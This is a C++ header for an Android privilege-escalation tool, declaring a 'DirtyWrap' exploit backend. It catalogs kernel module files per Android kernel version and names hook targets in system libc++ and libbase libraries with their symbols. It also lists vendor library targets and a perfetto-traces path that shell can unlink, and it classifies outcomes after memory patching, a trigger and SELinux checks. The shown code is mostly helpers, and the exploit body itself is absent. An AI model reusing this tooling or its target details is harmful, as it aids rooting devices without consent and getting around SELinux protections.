#ifndef LSPRIVILEGE_DIRTYWRAP_PROCEDURE_HPP
#define LSPRIVILEGE_DIRTYWRAP_PROCEDURE_HPP

#include "session/stage_types.hpp"
#include "support/path.hpp"

#include <array>
#include <cstddef>
#include <cstdint>
#include <expected>
#include <limits>
#include <string>
#include <string_view>

namespace lsprivilege::profile {
    struct kernel_offsets;
}

namespace lsprivilege::session {
    struct ExploitSession;
}

namespace lsprivilege::session::backend::dirtywrap {
    inline constexpr std::string_view kDirtyWrapHelperFilename =
            "dirtywrap-crash-dump-helper";

    struct DirtyWrapModule final {
        std::string_view kmi;
        std::string_view filename;
    };

    /* Backend-owned KMI module catalog. The only supported module artifacts are
     * dirtywrap-<kmi>.ko; SUBLEVEL does not participate in selection. */
    inline constexpr std::array<DirtyWrapModule, 8> kDirtyWrapModuleCatalog{{
            {"android12-5.10", "dirtywrap-android12-5.10.ko"},
            {"android13-5.10", "dirtywrap-android13-5.10.ko"},
            {"android13-5.15", "dirtywrap-android13-5.15.ko"},
            {"android14-5.15", "dirtywrap-android14-5.15.ko"},
            {"android14-6.1", "dirtywrap-android14-6.1.ko"},
            {"android15-6.6", "dirtywrap-android15-6.6.ko"},
            {"android16-6.12", "dirtywrap-android16-6.12.ko"},
            {"android17-6.18", "dirtywrap-android17-6.18.ko"},
    }};
    inline constexpr std::string_view kDirtyWrapCrashDumpPath =
            "/apex/com.android.runtime/bin/crash_dump64";
    struct DirtyWrapHookCandidate final {
        std::string_view path;
        std::string_view symbol;
    };
    inline constexpr std::array<DirtyWrapHookCandidate, 2>
            kDirtyWrapHookCandidates{{
                    {"/system/lib64/libc++.so",
                     "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_"},
                    {"/system/lib64/libbase.so",
                     "_ZN7android4base10LogMessageD1Ev"},
            }};
    inline constexpr std::array<std::string_view, 3> kDirtyWrapVendorTargets{
            "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
            "/vendor/lib64/libbinderdebug.so",
            "/vendor/lib64/libstagefrighthw.so",
    };
    /* init creates the once-mutex directly under perfetto-traces: init has
     * add_name/create there and shell can unlink the file under enforcing. */
    inline constexpr std::string_view kDirtyWrapInitMutexBasePath =
            "/data/misc/perfetto-traces";
    inline constexpr std::size_t kDirtyWrapHelperMaxBytes =
            std::size_t{1024} * 1024;
    inline constexpr std::size_t kDirtyWrapModuleMaxBytes =
            std::size_t{64} * 1024 * 1024;
    inline constexpr std::uint32_t kDirtyWrapTriggerParentWaitMs = 1000;

    struct DirtyWrapConfig final {
        std::uint32_t trigger_timeout_ms = 0;
        std::uint32_t helper_timeout_ms = 0;
    };

    enum class DirtyWrapConfigError : std::uint8_t {
        Ok = 0,
        TriggerTimeoutZero,
        HelperTimeoutZero,
    };

    enum class DirtyWrapKmiError : std::uint8_t {
        Ok = 0,
        MalformedRelease,
        UnknownKmi,
    };

    enum class DirtyWrapPathError : std::uint8_t {
        Ok = 0,
        Empty,
        EmbeddedNul,
        TooLong,
    };

    namespace dirtywrap_detail {
        [[nodiscard]] inline bool parse_u32(std::string_view text,
                                            std::size_t &pos,
                                            std::uint32_t &out) noexcept {
            if (pos >= text.size() || text[pos] < '0' || text[pos] > '9') {
                return false;
            }
            constexpr std::uint64_t kLimit =
                    std::numeric_limits<std::uint32_t>::max();
            std::uint64_t value = 0;
            while (pos < text.size() && text[pos] >= '0' &&
                   text[pos] <= '9') {
                const std::uint64_t digit = static_cast<std::uint64_t>(
                        static_cast<unsigned int>(text[pos] - '0'));
                if (value > (kLimit - digit) / 10U) return false;
                value = value * 10U + digit;
                ++pos;
            }
            out = static_cast<std::uint32_t>(value);
            return true;
        }
    } // namespace dirtywrap_detail

    /* Pure standard-uname parser: leading major.minor plus -androidN- yields
     * the canonical KMI androidN-major.minor; SUBLEVEL is ignored. */
    [[nodiscard]] inline std::expected<std::string, DirtyWrapKmiError>
    dirtywrap_kmi_from_release(std::string_view release) {
        std::size_t pos = 0;
        std::uint32_t major = 0;
        std::uint32_t minor = 0;
        if (!dirtywrap_detail::parse_u32(release, pos, major) ||
            pos >= release.size() || release[pos] != '.') {
            return std::unexpected(DirtyWrapKmiError::MalformedRelease);
        }
        ++pos;
        if (!dirtywrap_detail::parse_u32(release, pos, minor)) {
            return std::unexpected(DirtyWrapKmiError::MalformedRelease);
        }
        if (pos < release.size() && release[pos] != '.' &&
            release[pos] != '-') {
            return std::unexpected(DirtyWrapKmiError::MalformedRelease);
        }
        constexpr std::string_view kMarker = "-android";
        const std::size_t marker = release.find(kMarker);
        if (marker == std::string_view::npos) {
            return std::unexpected(DirtyWrapKmiError::MalformedRelease);
        }
        const std::size_t gen_start = marker + kMarker.size();
        std::size_t gen_end = gen_start;
        while (gen_end < release.size() && release[gen_end] >= '0' &&
               release[gen_end] <= '9') {
            ++gen_end;
        }
        if (gen_end == gen_start || gen_end >= release.size() ||
            release[gen_end] != '-') {
            return std::unexpected(DirtyWrapKmiError::MalformedRelease);
        }
        std::string kmi;
        kmi.reserve(24U);
        kmi.append("android");
        kmi.append(release.substr(gen_start, gen_end - gen_start));
        kmi.push_back('-');
        kmi.append(std::to_string(major));
        kmi.push_back('.');
        kmi.append(std::to_string(minor));
        return kmi;
    }

    [[nodiscard]] inline std::expected<std::string_view, DirtyWrapKmiError>
    module_filename_for_release(std::string_view release) {
        const std::expected<std::string, DirtyWrapKmiError> kmi =
                dirtywrap_kmi_from_release(release);
        if (!kmi.has_value()) {
            return std::unexpected(kmi.error());
        }
        for (const DirtyWrapModule &entry : kDirtyWrapModuleCatalog) {
            if (entry.kmi == *kmi) return entry.filename;
        }
        return std::unexpected(DirtyWrapKmiError::UnknownKmi);
    }

    [[nodiscard]] inline DirtyWrapConfigError validate_dirtywrap_config(
            const DirtyWrapConfig &config) noexcept {
        if (config.trigger_timeout_ms == 0) {
            return DirtyWrapConfigError::TriggerTimeoutZero;
        }
        if (config.helper_timeout_ms == 0) {
            return DirtyWrapConfigError::HelperTimeoutZero;
        }
        return DirtyWrapConfigError::Ok;
    }

    namespace dirtywrap_detail {
        [[nodiscard]] inline DirtyWrapPathError to_dirtywrap_path_error(
                support::PathError error) noexcept {
            switch (error) {
                case support::PathError::Ok:
                    return DirtyWrapPathError::Ok;
                case support::PathError::Empty:
                    return DirtyWrapPathError::Empty;
                case support::PathError::EmbeddedNul:
                    return DirtyWrapPathError::EmbeddedNul;
                case support::PathError::TooLong:
                    return DirtyWrapPathError::TooLong;
            }
            return DirtyWrapPathError::TooLong;
        }
    } // namespace dirtywrap_detail

    [[nodiscard]] inline DirtyWrapPathError dirtywrap_validate_path(
            std::string_view path, std::size_t capacity) noexcept {
        return dirtywrap_detail::to_dirtywrap_path_error(
                support::validate_path(path, capacity));
    }

    [[nodiscard]] inline std::expected<std::string, DirtyWrapPathError>
    dirtywrap_artifact_path(std::string_view home,
                            std::string_view filename,
                            std::size_t capacity) {
        auto result = support::join_path(home, filename, capacity);
        if (!result.has_value()) {
            return std::unexpected(
                    dirtywrap_detail::to_dirtywrap_path_error(result.error()));
        }
        return *result;
    }

    /* Classification of a DirtyWrap failure after cleanup was attempted.
     * Pre-patch failures with clean resources are clean skips; post-patch
     * failures are clean failures only when the transaction disarmed cleanly
     * (read-back proved every region original), was destroyed, and a trigger,
     * if potentially launched, left SELinux provably enforcing. Anything
     * dirty, unknown/unreadable, or refused stays Failed so the app records a
     * dirty boot. */
    enum class DirtyWrapTriggerOutcome : std::uint8_t {
        Ok = 0,
        ForkFailed,
        ChildFailed,
        WaitFailed,
        TimedOut,
    };

    /* Only a definite initial fork failure proves no trigger was launched;
     * every outcome after a successful fork is potentially triggered. */
    [[nodiscard]] constexpr bool dirtywrap_trigger_attempted(
            DirtyWrapTriggerOutcome outcome) noexcept {
        return outcome != DirtyWrapTriggerOutcome::ForkFailed;
    }

    struct DirtyWrapFailureState final {
        bool patch_attempted = false;
        bool trigger_attempted = false;
        bool regions_clean = false;
        bool transaction_destroyed = false;
        bool selinux_permissive = false;
        bool selinux_unknown = false;
    };

    [[nodiscard]] constexpr StageResult dirtywrap_failure_result(
            const DirtyWrapFailureState &state) noexcept {
        if (!state.regions_clean || !state.transaction_destroyed ||
            (state.trigger_attempted &&
             (state.selinux_permissive || state.selinux_unknown))) {
            return StageResult::Failed;
        }
        return state.patch_attempted ? StageResult::CleanFailure
                                     : StageResult::CleanSkip;
    }

    struct DirtyWrapProcedure final {
        [[gnu::noinline]] [[nodiscard]] static StageResult run(
                ExploitSession &session,
                const profile::kernel_offsets &decoded,
                const char *debug_dir, bool force_attack,
                const DirtyWrapConfig &config);
    };
} // namespace lsprivilege::session::backend::dirtywrap

#endif
